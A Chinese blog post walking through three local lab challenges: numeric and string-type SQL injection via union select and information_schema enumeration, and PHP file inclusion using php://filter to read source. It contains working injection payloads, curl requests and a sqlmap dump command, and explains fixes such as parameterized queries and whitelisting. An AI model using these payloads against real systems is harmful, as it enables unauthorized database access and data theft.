---
link: https://blog.csdn.net/2403_88102829/article/details/172695601
title: web从浅到深——数字型SQL注入/SQL联合查询/文件包含
description: 本文系统讲解数字型与字符型SQL注入的完整利用链：从真假条件判断、order by 确定列数、union select 定位回显位，到通过information_schema枚举库表字段并提取数据；同时剖析PHP文件包含漏洞，重点演示php://filter读取源码的原理与利用方法。强调参数化查询和白名单机制等核心修复方案，覆盖手工利用与sqlmap辅助验证场景。
keywords: 前端,sql,android,SQL注入,php,web安全,网络安全
author: Le_ee
date: 2026-12-18T13:13:45.000Z
publisher: CSDN博客
stats: paragraph=183 sentences=70, words=444
---

<meta name="referrer" content="no-referrer"/>

### 九：数字型 SQL 注入

数字型 SQL 注入：从判断到联合查询

页面提供一个用户 ID 查询框，参数通过 POST 提交。先枚举 ID 就能在 id=5 找到题目结果，但手工走完注入流程更适合理解数字型注入的判断方法。

环境：本地靶场 http://192.168.145.1:8107/ 。

#### 判断是否存在注入

页面是一个"查询用户"表单，输入账户 ID 后提交：

![](https://i-blog.csdnimg.cn/direct/8161bcbc3add4804a37250fae8185f6a.png#pic_center)

图 1

先枚举 ID 就能在 id=5 拿到题目结果：

![](https://i-blog.csdnimg.cn/direct/b5235bd1b69541bfa9c4cfb4d5496374.png#pic_center)

图 2

正常请求：

```
curl -X POST http://192.168.145.1:8107/index.php -d "id=1"
```

查看源码可以看到表单使用 POST 提交：

![](https://i-blog.csdnimg.cn/direct/fa8e9718277f4b20a60e7017bc06f9bf.png#pic_center)

图 3

返回的 HTML 中出现 hello,admin 和邮箱信息：

![](https://i-blog.csdnimg.cn/direct/9f7283105b9e4df293459375d786e324.png#pic_center)

图 4

![](https://i-blog.csdnimg.cn/direct/05d47403b91b4dacac4b4e1e59e70172.png#pic_center)

图 5

分别测试真假条件：

```
curl -X POST http://192.168.145.1:8107/index.php -d "id=1 and 1=1"
curl -X POST http://192.168.145.1:8107/index.php -d "id=1 and 1=2"
```

前者仍返回 admin，后者提示用户不存在：

![](https://i-blog.csdnimg.cn/direct/5c9c7f07be5744f2b3159f303b53b081.png#pic_center)

图 6

![](https://i-blog.csdnimg.cn/direct/8d1100fd270b445a935a4d2a0b76d6fe.png#pic_center)

图 7

说明输入进入了 SQL 条件。这里不需要闭合引号，属于数字型注入。

#### 确定列数与回显位

先用 order by 测列数：

```
id=1 order by 4   # &#x6B63;&#x5E38;
id=1 order by 5   # &#x5F02;&#x5E38;&#x6216;&#x65E0;&#x7ED3;&#x679C;
```

因此原查询有 4 列。接着让原查询不返回数据，再观察联合查询：

```
id=-1 union select 1,2,3,4
```

页面显示 hello,2 和 your email is: 4，可知第 2、4 列是回显位：

![](https://i-blog.csdnimg.cn/direct/4ad732de051842ce9b684dbd422a3540.png#pic_center)

图 8

#### 枚举库、表和字段

查询当前库与数据库版本：

```
-1 union select 1,database(),3,version()
```

![](https://i-blog.csdnimg.cn/direct/e40bd28c1b864a75bef0844310fc1417.png#pic_center)

图 9

枚举当前库的表：

```
-1 union select 1,group_concat(table_name),3,4 from information_schema.tables where table_schema=database()
```

![](https://i-blog.csdnimg.cn/direct/562317b78334426bb5ab9b1e66dc1cf3.png#pic_center)

图 10

得到表名 user 后，继续查询字段：

```
-1 union select 1,group_concat(column_name),3,4 from information_schema.columns where table_name=0x75736572
```

这里 0x75736572 是 user 的十六进制写法。返回字段为 id, username, password, message：

![](https://i-blog.csdnimg.cn/direct/50fe04a4812b4596bc3c4a5b64638774.png#pic_center)

图 11

最后读取 message：

```
-1 union select 1,2,3,group_concat(message) from user
```

页面回显 flag：

![](https://i-blog.csdnimg.cn/direct/38ddea1e2f21435bb9ff088ec311315e.png#pic_center)

图 12

用 sqlmap 复核也能直接导出 user 表：

![](https://i-blog.csdnimg.cn/direct/df0fee9119794664bf6202c34b9c2e34.png#pic_center)

图 13

#### 没有回显时怎么办

有稳定回显时，Union 注入效率最高。若页面不显示查询结果，可以根据响应差异做布尔盲注，或在严格授权的实验环境中用延时函数验证时间盲注。

#### 修复方式

使用参数化查询，让 SQL 结构和用户输入彻底分离；同时限制数据库账户权限，并对异常请求做记录与告警。仅过滤空格、引号或关键字很难覆盖编码和语法变形。

#### 小结

数字型注入的基本路线很清楚：真假条件确认注入，order by 判断列数，union select 找回显位，最后通过 information_schema 读取结构和数据。别忘了确认参数究竟来自 GET 还是 POST。

### 十：SQL 联合查询

字符型 SQL 注入：Union 联合查询实战

这一题也是联合查询，但参数被单引号包裹。数字型和字符型的差别不在 URL 长什么样，而在输入进入 SQL 后所处的语法位置。

环境：本地靶场 http://192.168.145.1:8108/ 。

#### 确认字符型注入

站点会跳转到 index.php?id=1 并显示一条笔记：

![](https://i-blog.csdnimg.cn/direct/d729b9c4f0644a0cadf222b9164faf1a.png#pic_center)

图 1

测试 id=1 and 1=2 时页面仍然返回原记录，因为字符串 '1 and 1=2' 在数值转换时仍可能取到开头的 1。

闭合引号后差异就明显了：

```
id=1' and '1'='1
id=1' and '1'='2
```

![](https://i-blog.csdnimg.cn/direct/2d5712a0e01a4768ad2255ba547daa39.png#pic_center)

图 2

![](https://i-blog.csdnimg.cn/direct/51dce77dd81242d2b8b8b4e6430fa3e4.png#pic_center)

图 3

真假条件对应空白和正常响应，说明需要先闭合单引号，再注释掉原查询剩余部分。

#### 猜列数和回显位

```
id=1' order by 3--+
id=1' order by 4--+
```

第一个正常，第二个报错，因此共有 3 列：

![](https://i-blog.csdnimg.cn/direct/09d521031c4f407787c09f1bcc3eddee.png#pic_center)

图 4

![](https://i-blog.csdnimg.cn/direct/ad0e83a61af44a59b8ad538914991ebf.png#pic_center)

图 5

–+ 中的 + 在查询字符串里会被解码为空格，用来满足 MySQL 对 – 注释符的空格要求。

找回显位：

```
id=-1' union select 1,2,3--+
```

标题显示 2、正文显示 3，说明第 2、3 列可见：

![](https://i-blog.csdnimg.cn/direct/f78d85729eef40fa8ddf5c739d584419.png#pic_center)

图 6

#### 读取数据

当前数据库和版本：

```
-1' union select 1,database(),version()--+
```

结果显示数据库名为 note：

![](https://i-blog.csdnimg.cn/direct/f9f728a923894023b4c81133a91a8d96.png#pic_center)

图 7

继续枚举表：

```
-1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()--+
```

得到 fl4g,notes：

![](https://i-blog.csdnimg.cn/direct/8e3053757ae04a06b0244d3b703ec969.png#pic_center)

图 8

枚举 fl4g 的字段：

```
-1' union select 1,2,group_concat(column_name) from information_schema.columns where table_name=0x666c3467--+
```

返回字段 fllllag，最终查询：

![](https://i-blog.csdnimg.cn/direct/b656828c6042479a8f1369d8a9e0897d.png#pic_center)

图 9

```
-1' union select 1,2,fllllag from fl4g--+
```

![](https://i-blog.csdnimg.cn/direct/bb9ad26d5b06499c94daa573f6ec5d91.png#pic_center)

图 10

#### 关于自动化工具

手工确认参数、注入类型和回显方式后，授权环境中也可以用 sqlmap 做复核：

```
sqlmap -u "http://192.168.145.1:8108/index.php?id=1" --batch -D note -T fl4g --dump
```

![](https://i-blog.csdnimg.cn/direct/9f45dcf3c4444e1ca76c78cb11352feb.png#pic_center)

图 11

自动化结果不能替代对原查询结构的理解；遇到空值、类型冲突或过滤规则时，手工判断仍然更可靠。

#### 小结

这题的重点是引号闭合和注释符。确认注入后，仍然沿用"列数 → 回显位 → 库表字段 → 数据"的路线。修复方案同样是参数化查询，而不是继续堆关键字黑名单。

### 十一：文件包含

利用 php://filter 读取源码

页面标题直接写着 LFI，但提交普通文件路径始终只得到 error file or error method。这说明题目并不是简单地让我们输入 /etc/passwd，而是还有一层格式判断。

环境：本地靶场 http://192.168.145.1:8109/ 。

#### 为什么直接包含 PHP 文件看不到源码

页面只有一个输入框和提交按钮：

![](https://i-blog.csdnimg.cn/direct/790d9ae75caf44dc9b56b17d58b8beec.png#pic_center)

图 1

查看源码，表单通过 POST 把输入提交给 file 字段：

![](https://i-blog.csdnimg.cn/direct/c9cbc0ffced044b3bf1bc220ca0e2c55.png#pic_center)

图 2

直接提交普通路径，页面只返回：

![](https://i-blog.csdnimg.cn/direct/97659c4ed082483e8461100441d9a37a.png#pic_center)

图 3

当 include() 加载 PHP 文件时，其中的会被解释执行，而不是作为文本输出。想查看源码，需要先让 PHP 流过滤器把内容转成 Base64。

标准形式是：

```
php://filter/read=convert.base64-encode/resource=index.php
```

通过表单的 file 字段提交后，页面返回一长串 Base64：

![](https://i-blog.csdnimg.cn/direct/f3f54eeb4d644d43acc089a820a2a447.png#pic_center)

图 4

解码即可得到 index.php 源码，并从中找到题目所需信息：

![](https://i-blog.csdnimg.cn/direct/e0988917a2394413a10fec41ffc2abb5.png#pic_center)

图 5

#### 漏洞成因

根本问题是 include 的文件路径由用户输入控制。源码中如果只用 explode()、字符串拼接或简单替换做过滤，攻击者往往可以沿着预期格式重新组合 payload。

修复时应使用明确的白名单映射，例如让 page=help 只对应服务端预先定义的 help.php，不要把用户输入直接当路径。还应关闭不必要的 URL 包装器，并确保应用账户只能读取业务需要的文件。

#### 小结

php://filter/read=convert.base64-encode/resource=... 的意义不是"绕过所有过滤"，而是把本来会执行的 PHP 源码编码后输出。是否可用，仍取决于具体代码、PHP 配置和输入校验方式。
